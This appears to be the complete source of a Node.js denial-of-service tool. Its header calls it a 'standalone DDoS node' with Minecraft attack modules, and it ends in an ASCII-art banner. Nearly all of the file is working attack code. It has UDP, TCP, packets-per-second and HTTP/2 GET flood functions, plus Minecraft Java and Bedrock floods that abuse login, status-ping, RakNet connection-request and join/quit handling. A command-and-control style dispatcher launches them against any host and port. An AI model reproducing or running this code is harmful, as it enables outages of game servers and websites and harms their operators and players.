#!/usr/bin/env node
/**
 * ================================================================
 *   STANDALONE DDoS NODE — TERMUX SAFE (ZERO DEPS)
 *   + MINECRAFT ATTACK MODULES (JAVA + BEDROCK + RAKNET)
 * ================================================================
 *   L4: UDP | PPS | TCP | UDPFLOOD | PPSFLOOD
 *   L7: FLOOD (HTTP/2 GET)
 *   MC: MCJAVA | MCBEDROCK | MCPING | MCJOIN | RAKNET | MCPROTO
 * ================================================================
 *   MADE BY GHOSTBYTE443  //  MC MODULE BY ghostbyte443
 * ================================================================
 */

'use strict';

const dgram    = require('dgram');
const net      = require('net');
const http2    = require('http2');
const crypto   = require('crypto');
const readline = require('readline');

const isTTY = process.stdout.isTTY;
const wrap = (code) => (s) => isTTY ? `\x1b[${code}m${s}\x1b[0m` : String(s);
const C = {
  cyan: wrap('36'), magenta: wrap('35'), yellow: wrap('33'), green: wrap('32'),
  red: wrap('31'), gray: wrap('90'), white: wrap('37'), bold: wrap('1'),
};

const CONFIG = {
  threads: {
    UDP: 32, PPS: 64, TCP: 100, UDPFLOOD: 128, PPSFLOOD: 96, FLOOD: 200,
    MCJAVA: 80, MCBEDROCK: 120, MCPING: 150, MCJOIN: 60, RAKNET: 200, MCPROTO: 90,
  },
  tuning: {
    udpPayloadSize: 1024, udpSmallPayload: 28, udpBigPayload: 65507,
    ppsFloodSize: 32, http2Streams: 250,
    mcJoinDelay: 300, mcProtoMix: 5,
  },
};

function RB(n) {
  try { return crypto.randomBytes(n); }
  catch (_) { const b = Buffer.allocUnsafe(n); for (let i=0;i<n;i++) b[i]=(Math.random()*256)|0; return b; }
}
function RS(n = 16) { return RB(n).toString('hex').slice(0, n); }
function log(tag, msg) { console.log(C.cyan(`[${tag}]`) + ' ' + C.white(msg)); }

// ============================================================
//  VARINT / STRING HELPERS (Minecraft protocol)
// ============================================================
function varint(n) {
  const out = [];
  n = n >>> 0;
  do { let b = n & 0x7f; n >>>= 7; if (n) b |= 0x80; out.push(b); } while (n);
  return Buffer.from(out);
}
function mcString(s) {
  const b = Buffer.from(s, 'utf8');
  return Buffer.concat([varint(b.length), b]);
}
function mcPkt(id, ...parts) {
  const body = Buffer.concat([varint(id), ...parts]);
  return Buffer.concat([varint(body.length), body]);
}
function mcHandshake(host, port, state = 2) {
  return mcPkt(0x00,
    varint(765),                    // protocol version (1.20.4)
    mcString(host),
    Buffer.from([(port >> 8) & 0xff, port & 0xff]),
    varint(state)
  );
}

// ============================================================
//  ORIGINAL L4 / L7 METHODS (unchanged)
// ============================================================
function attackUDP(target, dur) {
  const { host, port } = target, size = CONFIG.tuning.udpPayloadSize;
  const end = Date.now() + dur, socks = [];
  for (let i = 0; i < CONFIG.threads.UDP; i++) {
    const s = dgram.createSocket('udp4'); try { s.unref(); } catch(_) {}
    socks.push(s);
    const loop = () => { if (Date.now() > end) return; try { s.send(RB(size), port, host); } catch(_) {} setImmediate(loop); };
    loop();
  }
  setTimeout(() => socks.forEach(s => { try { s.close(); } catch(_) {} }), dur + 500);
  log('UDP', `randomized ${size}B packets -> ${host}:${port}`);
}

function attackPPS(target, dur) {
  const { host, port } = target, size = CONFIG.tuning.udpSmallPayload;
  const end = Date.now() + dur, socks = [];
  for (let i = 0; i < CONFIG.threads.PPS; i++) {
    const s = dgram.createSocket('udp4'); try { s.unref(); } catch(_) {}
    socks.push(s);
    const loop = () => { if (Date.now() > end) return; try { s.send(RB(size), port, host); } catch(_) {} setImmediate(loop); };
    loop();
  }
  setTimeout(() => socks.forEach(s => { try { s.close(); } catch(_) {} }), dur + 500);
  log('PPS', `small ${size}B packets -> ${host}:${port}`);
}

function attackTCP(target, dur) {
  const { host, port } = target, end = Date.now() + dur;
  function worker() {
    if (Date.now() > end) return;
    const sock = net.connect({ host, port });
    try { sock.setNoDelay(true); sock.setKeepAlive(true, 1000); } catch(_) {}
    sock.on('connect', () => {
      const pump = () => { if (Date.now() > end) { try { sock.destroy(); } catch(_) {} return; } try { sock.write(RB(1024)); } catch(_) {} setImmediate(pump); };
      pump();
    });
    sock.on('error', () => {});
    sock.on('close', () => { if (Date.now() < end) setTimeout(worker, 5); });
  }
  for (let i = 0; i < CONFIG.threads.TCP; i++) worker();
  log('TCP', `spoofed data flood -> ${host}:${port}`);
}

function attackUDPFLOOD(target, dur) {
  const { host, port } = target, size = CONFIG.tuning.udpBigPayload;
  const end = Date.now() + dur, socks = [], buf = RB(size);
  for (let i = 0; i < CONFIG.threads.UDPFLOOD; i++) {
    const s = dgram.createSocket('udp4'); try { s.unref(); } catch(_) {}
    socks.push(s);
    const loop = () => { if (Date.now() > end) return; try { s.send(buf, port, host); } catch(_) {} setImmediate(loop); };
    loop();
  }
  setTimeout(() => socks.forEach(s => { try { s.close(); } catch(_) {} }), dur + 500);
  log('UDPFLOOD', `big ${size}B frames -> ${host}:${port}`);
}

function attackPPSFLOOD(target, dur) {
  const { host, port } = target, size = CONFIG.tuning.ppsFloodSize;
  const end = Date.now() + dur, socks = [], buf = RB(size);
  for (let i = 0; i < CONFIG.threads.PPSFLOOD; i++) {
    const s = dgram.createSocket('udp4'); try { s.unref(); } catch(_) {}
    socks.push(s);
    const loop = () => { if (Date.now() > end) return; try { s.send(buf, port, host); } catch(_) {} loop(); };
    setImmediate(loop);
  }
  setTimeout(() => socks.forEach(s => { try { s.close(); } catch(_) {} }), dur + 500);
  log('PPSFLOOD', `small ${size}B high-pps -> ${host}:${port}`);
}

function attackFLOOD(target, dur) {
  const host = target.host, port = target.port || 443, path = target.path || '/';
  const end = Date.now() + dur, scheme = port === 443 ? 'https://' : 'http://';
  function spawn() {
    if (Date.now() > end) return;
    let client;
    try { client = http2.connect(scheme + host + ':' + port); } catch(_) { setTimeout(spawn, 100); return; }
    client.on('error', () => {});
    client.on('goaway', () => { try { client.close(); } catch(_) {} });
    client.on('close', () => { if (Date.now() < end) setTimeout(spawn, 60); });
    for (let i = 0; i < CONFIG.tuning.http2Streams; i++) {
      if (Date.now() > end) break;
      try {
        const req = client.request({
          ':method': 'GET', ':path': path + '?' + RS(12),
          'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) ' + RS(6),
          'cache-control': 'no-cache', 'accept': '*/*',
        });
        req.on('error', () => {});
        req.on('response', () => req.resume());
        req.setTimeout(3000, () => { try { req.close(); } catch(_) {} });
        req.end();
      } catch(_) {}
    }
  }
  for (let t = 0; t < CONFIG.threads.FLOOD; t++) spawn();
  log('FLOOD', `HTTP/2 GET massive -> ${host}${path}`);
}

// ============================================================
//  MINECRAFT: JAVA — Login Flood (25565 TCP)
//  Sends thousands of handshake + login_start packets
// ============================================================
function attackMCJAVA(target, dur) {
  const host = target.host, port = target.port || 25565;
  const end = Date.now() + dur;

  function worker() {
    if (Date.now() > end) return;
    const sock = net.connect({ host, port });
    try { sock.setNoDelay(true); } catch(_) {}
    sock.on('connect', () => {
      // Send handshake (state=2 login)
      try { sock.write(mcHandshake(host, port, 2)); } catch(_) {}
      // Send login_start with random username
      const user = 'Player_' + RS(6);
      const uuid = RB(16);
      const pkt = mcPkt(0x00, mcString(user), uuid);
      try { sock.write(pkt); } catch(_) {}
      // Pump garbage to keep socket busy
      const pump = () => {
        if (Date.now() > end) { try { sock.destroy(); } catch(_) {} return; }
        try { sock.write(RB(64)); } catch(_) {}
        setImmediate(pump);
      };
      pump();
    });
    sock.on('error', () => {});
    sock.on('close', () => { if (Date.now() < end) setTimeout(worker, 5); });
  }

  for (let i = 0; i < CONFIG.threads.MCJAVA; i++) worker();
  log('MCJAVA', `login flood -> ${host}:${port}`);
}

// ============================================================
//  MINECRAFT: JAVA — MCPING (status request flood, 25565 TCP)
// ============================================================
function attackMCPING(target, dur) {
  const host = target.host, port = target.port || 25565;
  const end = Date.now() + dur;

  function worker() {
    if (Date.now() > end) return;
    const sock = net.connect({ host, port });
    try { sock.setNoDelay(true); } catch(_) {}
    sock.on('connect', () => {
      try {
        // Handshake status (state=1)
        sock.write(mcHandshake(host, port, 1));
        // Status request
        sock.write(mcPkt(0x00));
        // Immediately close — triggers server-side player list query
        setTimeout(() => { try { sock.destroy(); } catch(_) {} }, 50);
      } catch(_) {}
    });
    sock.on('error', () => {});
    sock.on('close', () => { if (Date.now() < end) setImmediate(worker); });
  }

  for (let i = 0; i < CONFIG.threads.MCPING; i++) worker();
  log('MCPING', `status query flood -> ${host}:${port}`);
}

// ============================================================
//  MINECRAFT: BEDROCK / RAKNET — Unconnected Ping (19132 UDP)
// ============================================================
function raknetUnconnPing() {
  const time = RB(8);
  const guid = RB(8);
  const magic = Buffer.from('00ffff00fefefefefdfdfdfd12345678', 'hex');
  return Buffer.concat([Buffer.from([0x01]), time, guid, magic]);
}
function raknetUnconnPingOpen() {
  const time = RB(8);
  const guid = RB(8);
  const magic = Buffer.from('00ffff00fefefefefdfdfdfd12345678', 'hex');
  return Buffer.concat([Buffer.from([0x02]), time, guid, magic]);
}

function attackMCBEDROCK(target, dur) {
  const host = target.host, port = target.port || 19132;
  const end = Date.now() + dur, socks = [];
  const ping = raknetUnconnPing();
  const open = raknetUnconnPingOpen();

  for (let i = 0; i < CONFIG.threads.MCBEDROCK; i++) {
    const s = dgram.createSocket('udp4'); try { s.unref(); } catch(_) {}
    socks.push(s);
    let n = 0;
    const loop = () => {
      if (Date.now() > end) return;
      try {
        // Alternate between unconnected ping & open connection request
        s.send((n++ & 1) ? ping : open, port, host);
      } catch(_) {}
      setImmediate(loop);
    };
    loop();
  }
  setTimeout(() => socks.forEach(s => { try { s.close(); } catch(_) {} }), dur + 500);
  log('MCBEDROCK', `raknet ping+open -> ${host}:${port}`);
}

// ============================================================
//  MINECRAFT: RAKNET — Connection Request Amplification
//  Uses 0x05 (Connection Request) which triggers server replies
// ============================================================
function raknetConnectionReq() {
  const magic = Buffer.from('00ffff00fefefefefdfdfdfd12345678', 'hex');
  const clientGuid = RB(8);
  const time = RB(8);
  const mtu = Buffer.from([0x04, 0x00]); // mtu size
  return Buffer.concat([Buffer.from([0x05]), magic, clientGuid, time, mtu]);
}

function attackRAKNET(target, dur) {
  const host = target.host, port = target.port || 19132;
  const end = Date.now() + dur, socks = [];
  const req = raknetConnectionReq();

  for (let i = 0; i < CONFIG.threads.RAKNET; i++) {
    const s = dgram.createSocket('udp4'); try { s.unref(); } catch(_) {}
    socks.push(s);
    const loop = () => {
      if (Date.now() > end) return;
      try { s.send(req, port, host); } catch(_) {}
      setImmediate(loop);
    };
    loop();
  }
  setTimeout(() => socks.forEach(s => { try { s.close(); } catch(_) {} }), dur + 500);
  log('RAKNET', `connection request amp -> ${host}:${port}`);
}

// ============================================================
//  MINECRAFT: MCJOIN — Rapid Join / Quit (Java)
//  Opens, handshakes, login_start, and immediately disconnects
// ============================================================
function attackMCJOIN(target, dur) {
  const host = target.host, port = target.port || 25565;
  const end = Date.now() + dur;

  function worker() {
    if (Date.now() > end) return;
    const sock = net.connect({ host, port });
    try { sock.setNoDelay(true); } catch(_) {}
    sock.on('connect', () => {
      try {
        sock.write(mcHandshake(host, port, 2));
        const uuid = RB(16);
        sock.write(mcPkt(0x00, mcString('J' + RS(5)), uuid));
      } catch(_) {}
      setTimeout(() => { try { sock.destroy(); } catch(_) {} }, CONFIG.tuning.mcJoinDelay);
    });
    sock.on('error', () => {});
    sock.on('close', () => { if (Date.now() < end) setImmediate(worker); });
  }
  for (let i = 0; i < CONFIG.threads.MCJOIN; i++) worker();
  log('MCJOIN', `rapid join/quit -> ${host}:${port}`);
}

// ============================================================
//  MINECRAFT: MCPROTO — Protocol-aware Mixed Flood
//  Mixes valid handshake, login, and garbage to overload parser
// ============================================================
function attackMCPROTO(target, dur) {
  const host = target.host, port = target.port || 25565;
  const end = Date.now() + dur;

  function worker() {
    if (Date.now() > end) return;
    const sock = net.connect({ host, port });
    try { sock.setNoDelay(true); } catch(_) {}
    sock.on('connect', () => {
      try {
        // 1. Valid handshake (unknown protocol version to confuse)
        const protoVer = 700 + ((Math.random() * 100) | 0);
        const body = Buffer.concat([
          varint(0x00),
          varint(protoVer),
          mcString(host),
          Buffer.from([(port >> 8) & 0xff, port & 0xff]),
          varint(2),
        ]);
        sock.write(Buffer.concat([varint(body.length), body]));

        // 2. Malformed login packets
        for (let i = 0; i < CONFIG.tuning.mcProtoMix; i++) {
          try { sock.write(mcPkt(0x00, mcString('X' + RS(8)), RB(16))); } catch(_) {}
          try { sock.write(RB(128)); } catch(_) {}
        }
      } catch(_) {}
      setTimeout(() => { try { sock.destroy(); } catch(_) {} }, 200);
    });
    sock.on('error', () => {});
    sock.on('close', () => { if (Date.now() < end) setImmediate(worker); });
  }
  for (let i = 0; i < CONFIG.threads.MCPROTO; i++) worker();
  log('MCPROTO', `mixed proto flood -> ${host}:${port}`);
}

// ============================================================
//  DISPATCHER
// ============================================================
const METHODS = {
  UDP: attackUDP, PPS: attackPPS, TCP: attackTCP,
  UDPFLOOD: attackUDPFLOOD, PPSFLOOD: attackPPSFLOOD, FLOOD: attackFLOOD,
  // Minecraft
  MCJAVA:    attackMCJAVA,
  MCPING:    attackMCPING,
  MCBEDROCK: attackMCBEDROCK,
  RAKNET:    attackRAKNET,
  MCJOIN:    attackMCJOIN,
  MCPROTO:   attackMCPROTO,
};

function launch(method, target, dur) {
  const m = METHODS[method];
  if (!m) return log('ERR', `unknown method ${method}`);
  console.log(C.green(`\n[CNC] ${method} -> ${target.host}:${target.port} (${dur / 1000}s)\n`));
  m(target, dur);
}

// ============================================================
//  BANNER
// ============================================================
function banner() {
  console.log(C.cyan(`
  ⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠟⣩⣵⣶⣶⣿⣿⢿⣷⣾⣿⣶⣶⡴⣠⣍⡻⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⢉⣴⣿⣿⣿⣿⣿⣿⡏⢂⣿⣿⣿⢻⡟⣴⣿⠟⢻⣶⣝⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠟⠀⣹⠏⣽⡿⢋⣾⣿⣿⠀⣼⣿⣿⠇⡟⣴⣿⠏⡄⠰⢿⢹⡣⡹⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡏⢀⣼⠏⣼⡟⢡⣿⡿⠋⠀⠇⣿⣿⣶⠸⢰⡟⠁⠀⠀⣬⡅⢨⡅⣷⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣇
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡏⠀⣼⡏⣼⡟⡀⠾⠋⠀⠀⠀⢠⣿⣿⡇⠃⠛⠁⢠⣤⢱⠋⠀⣼⠁⣿⠂⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠁⣸⣷⢱⡟⡀⡔⠑⠂⠀⣠⠀⢸⣿⣿⢁⠀⠀⠀⡄⠀⢀⡔⠘⠋⠠⠃⠀⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇⢀⣿⡇⡼⠑⢸⢃⢏⡀⣿⣿⠀⢸⣿⣿⠘⢰⣦⣔⣳⣄⣸⣧⣤⡄⠀⠀⠀⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇⠀⣿⣧⢧⠃⠈⠢⡊⠃⣿⡟⠀⢸⣿⣿⡆⣾⣿⣿⣿⣿⣿⣿⠋⠀⠀⠀⣰⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣇⠀⢹⠈⠀⠀⠐⡀⠉⣀⢻⡇⠀⣬⣿⣿⠀⣿⣿⣿⣿⣿⣏⣭⡀⠂⠀⢀⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡄⠈⠃⠀⠢⠎⢀⣾⣿⣧⠃⠀⣿⣿⣽⠀⣿⣿⣿⣿⣿⣿⣾⡁⠀⡤⢠⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣯⠃⢐⠁⠐⠂⣸⣿⣿⣿⣦⡀⠀⣿⣯⢸⣿⣿⣿⣿⣏⣙⣿⢃⣦⡆⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⡆⠆⠀⠈⠰⢿⣛⣻⢿⣿⡇⠸⣿⣿⢸⣿⣿⣿⣿⣿⢟⣵⢈⣿⡇⣼⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇⢠⠞⣡⣾⣿⣿⣿⣷⡍⡇⡆⣹⣿⠐⠝⠻⣿⢟⣵⣿⣿⢀⣿⡇⡿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡟⡰⢡⣾⣿⣿⣿⣿⣿⣿⣿⡌⠀⢈⣿⢸⣿⣷⣶⣾⣿⣿⣿⢸⣿⡇⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠘⣡⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣄⠈⣿⢸⣿⣿⣿⣿⣿⣿⣿⠀⣿⡇⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇⣰⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡄⣿⡘⣿⣿⣿⣿⣿⣿⣿⠀⣿⡇⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⣱⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⢛⣥⣾⡷⠃⡇⣿⣿⣿⣿⣿⣿⣿⡇⣿⢳⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡟⣰⣿⣿⣿⣿⣿⣿⣿⣿⣿⠟⢰⣿⣟⣿⣿⠀⠠⠻⢿⣿⣿⣿⣿⣿⠃⠏⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠟⣴⣿⣿⣿⣿⣿⣿⣿⣿⡿⢃⣼⣿⣿⣭⣙⢿⠀⠀⣼⣷⣾⣭⣙⣻⠏⢈⢄⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠃⣼⣿⣿⣿⣿⣿⣿⣿⣿⠟⢁⣾⣿⣿⣿⣿⣿⣿⠀⢠⣿⣿⣿⣿⣿⣿⣿⣶⣮⣙⡿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡟⡕⣼⣿⣿⣿⣿⣿⣿⣿⣿⢋⢢⣾⣿⣿⣿⣿⣿⣿⠇⣼⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣶⣝⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⢋⡜⣼⣿⣿⣿⣿⣿⣿⣿⡿⢣⢢⣿⣿⣿⣿⣿⣿⣿⣋⣼⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣾⣻⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⡿⢣⡞⢸⣿⣿⣿⣿⣿⣷⣶⣭⣁⠿⣏⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠯⣰⣩⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⠟⣴⠟⣠⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣬⡸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠇⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⢋⣾⣏⣼⣿⣿⡿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣮⡛⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⣼⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⡿⢣⣿⣿⣿⣬⡳⣿⣿⣼⠿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣶⣝⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣯⢻⣿⣿⣿⣿⣿⣿⣿⣿⢡⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿
⣿⣿⣿⡟⣰⣿⣿⣿⣿⣿⣿⣶⡝⠿⣿⣮⣝⠿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣮⣝⡻⢿⣿⣿⣿⣿⣿⣿⣿⣿⣧⡹⣿⣿⣿⣿⣿⡿⢡⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡗
⣿⣿⢏⣼⣿⣿⣿⣿⣿⣿⣿⠟⣡⣷⡌⢙⠿⣿⣦⣝⡿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣮⣝⣛⠿⣿⣿⣿⣿⣿⣿⡜⢿⡿⠿⣋⣵⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣇
⡿⢡⣾⣿⣿⣿⣿⣿⣿⣯⡋⣼⣿⣿⡅⠿⠅⢠⣭⣛⠿⠿⣾⣯⣿⣛⡿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣶⣯⣝⡻⢿⣿⡿⢰⣶⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇
⡇⢿⣿⣿⣿⣿⣿⣿⣿⣿⣯⢌⠻⣿⣿⠰⣶⡸⣿⣿⣎⢷⣶⣯⣍⣛⣻⠷⢾⣭⣙⣻⠿⢿⣿⣿⣿⣿⣿⣿⣿⣷⣌⢻⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇
⣷⣮⡙⢿⣿⣿⣿⣿⣿⣿⣿⣆⢦⠻⡟⠀⠋⠁⢻⣿⣿⡎⣿⣿⢿⣿⣿⣮⣶⣶⣯⣭⣙⡛⠶⠶⣿⣿⣿⣿⣿⣿⣿⣧⡸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇
⣿⣿⣿⣦⡙⢿⣿⣿⣿⣿⣿⣿⡜⣷⡑⢸⡇⠂⠘⣿⣿⡇⣿⣿⢸⣿⣿⡿⢟⣛⣩⣭⣭⣭⣤⡄⢿⣿⣿⣿⣿⣿⣿⣿⣷⣌⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇
⣿⣿⣿⣿⣿⣦⡙⢿⣿⣿⣿⣿⣿⡙⣿⡄⠻⣌⠀⠈⠛⣸⣿⡟⡸⠋⣡⣶⣿⣿⣿⣿⣿⣿⣿⣿⡜⢿⣿⣿⣿⣿⣿⣿⣿⣿⢃⢙⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇
⣿⣿⣿⣿⣿⣿⣿⣷⣌⠻⣿⣿⣿⣿⣝⣛⠀⢐⣲⣥⣤⣭⣭⡅⢀⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⢸⣿⣿⣿⣿⣿⣿⣿⣿⡞⣆⠓⠘⢿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣦⡙⠟⣛⣥⣶⣿⣿⣿⣿⣿⣿⣿⡇⣸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⢃⣿⠟⡐⢸⣿⡟⠘⣿⣿⡒⣿⣆⢳⣄⠙⣿⣿⣿⣿⣿⣿⣿⣿⣧⣿⣿⡇
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠟⣡⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠣⣾⢏⣼⡗⢸⣿⡇⣧⠸⣿⣧⠹⣿⣆⢻⣷⣌⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇
⣿⣿⣿⣿⣿⣿⣿⣿⠟⣡⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡟⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⢡⡿⢢⣾⣿⡇⡼⢿⢹⣿⡇⠸⣿⡄⡙⣿⣎⣯⣿⣷⡈⢻⣿⣿⣿⣿⣿⣿⣿⡇
⣿⣿⣿⣿⣿⣿⡿⢡⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣧⡹⣿⣿⣿⣿⣿⣿⣿⣿⠏⠉⣰⣿⣿⣿⢱⡿⢣⣿⣿⡇⣰⣾⢢⢣⣿⢃⣿⣿⣿⣿⠀⠻⣿⣿⣿⣿⣿⣿⡇
⣿⣿⣿⣿⣿⡟⣱⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠌⠎⢻⣿⣿⣿⣿⣿⣿⠖⣾⣿⣿⣿⡇⡾⢣⣿⣿⣿⢳⣿⢇⡞⣾⢏⣾⣿⣿⣿⣿⣇⠀⡘⣿⣿⣿⣿⣿⡇
⣿⣿⣿⣿⡟⣰⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣾⣷⣾⣿⣿⣿⣿⣿⣿⣾⣿⣿⣿⣿⢀⣱⣿⣿⣿⡏⢘⢇⣾⡇⠋⣸⣿⣿⣿⣿⣿⣿⠀⢳⡸⣿⣿⣿⣿⡇
⣿⣿⣿⡟⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣿⣿⣿⣿⣷⣀⣾⣿⣿⣶⣿⣿⣿⣿⣿⣿⣿⠀⢸⣧⢹⣿⣿⣿⡇
⣿⣿⣿⠃⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⢻⣿⣿⣿⣿⣿⢏⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡆⠀⣿⡆⢿⣿⣿⡇
